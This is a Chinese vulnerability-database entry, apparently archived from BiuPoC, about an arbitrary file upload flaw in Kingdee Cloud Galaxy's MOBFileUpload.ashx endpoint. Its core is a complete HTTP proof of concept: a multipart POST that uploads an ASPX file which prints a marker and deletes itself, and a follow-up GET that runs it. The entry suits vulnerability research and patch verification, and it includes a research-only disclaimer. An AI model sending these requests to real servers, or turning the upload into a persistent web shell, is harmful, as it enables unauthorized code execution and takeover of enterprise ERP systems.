---
title: 金蝶云星空 /MOBFileUpload.ashx 路径存在任意文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: 金蝶
product: 金蝶云星空
published: '2022-09-09'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/644e9e78-5eef-4101-a20a-d1f0b3154107
biupoc_url: https://poc.biu.life/ti/QJHTZND3Gbu7IO74G2w7VMWRSdF-LTPWizGsGtPf8B7exLRS5ibkwENoBe8KkHn29zlgMfDqCac9Yn3GD39ELVCE5zgAy34Kn4M5eRs9T6APQYuPyYfu2EnFtF8n4mwTtg8-
references: []
---

# 金蝶云星空 /MOBFileUpload.ashx 路径存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QJHTZND3Gbu7IO74G2w7VMWRSdF-LTPWizGsGtPf8B7exLRS5ibkwENoBe8KkHn29zlgMfDqCac9Yn3GD39ELVCE5zgAy34Kn4M5eRs9T6APQYuPyYfu2EnFtF8n4mwTtg8-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：金蝶云星空
- **收录日期**：2022-09-09
- **PoC 状态**：Public

## 描述

金蝶 K/3 以企业基础管理为核心设计思想，对覆盖产品（服务）价值链的业务的流程进行全面的计划、组织、协调，及对业务的有效处理和有效控制的管理。针对战略企业管理的特点，强调对企业基础数据、基本业务流程、内部控制、知识管理、员工行为规范等管理，通过丰富的工具与方法有机整合并提供贯穿战略企业管理全过程所需的决策信息，实时监控战略执行过程中的问题，帮助企业创造持续增长的核心竞争力。金蝶K3存在任意文件上传漏洞，攻击者可利用该漏洞上传恶意文件，并控制服务器权限

## PoC

```http
POST /k3cloud/FileUploadServices/MOBFileUpload.ashx HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=26b6e55df2a6a2f5f95457fedd373ebf

--26b6e55df2a6a2f5f95457fedd373ebf
Content-Disposition: form-data; name="submit"

submit
--26b6e55df2a6a2f5f95457fedd373ebf
Content-Disposition: form-data; name="file"; filename="6bed8c1ef7.aspx"
Content-Type: text/plain

<%@Page Language="C#"%><%Response.Write("622ba2d1d85d38c72403aec3b9aaf411");System.IO.File.Delete(Request.PhysicalPath);%>
--26b6e55df2a6a2f5f95457fedd373ebf--


GET /k3cloud/FileUploadServices/uploadfiles/6bed8c1ef7.aspx HTTP/1.1
Host:
```

独立文件：[`pocs/2022/2022_金蝶云星空-mobfileupload-ashx-路径存在任意文件上传漏洞.http`](../../pocs/2022/2022_金蝶云星空-mobfileupload-ashx-路径存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/644e9e78-5eef-4101-a20a-d1f0b3154107
- 无
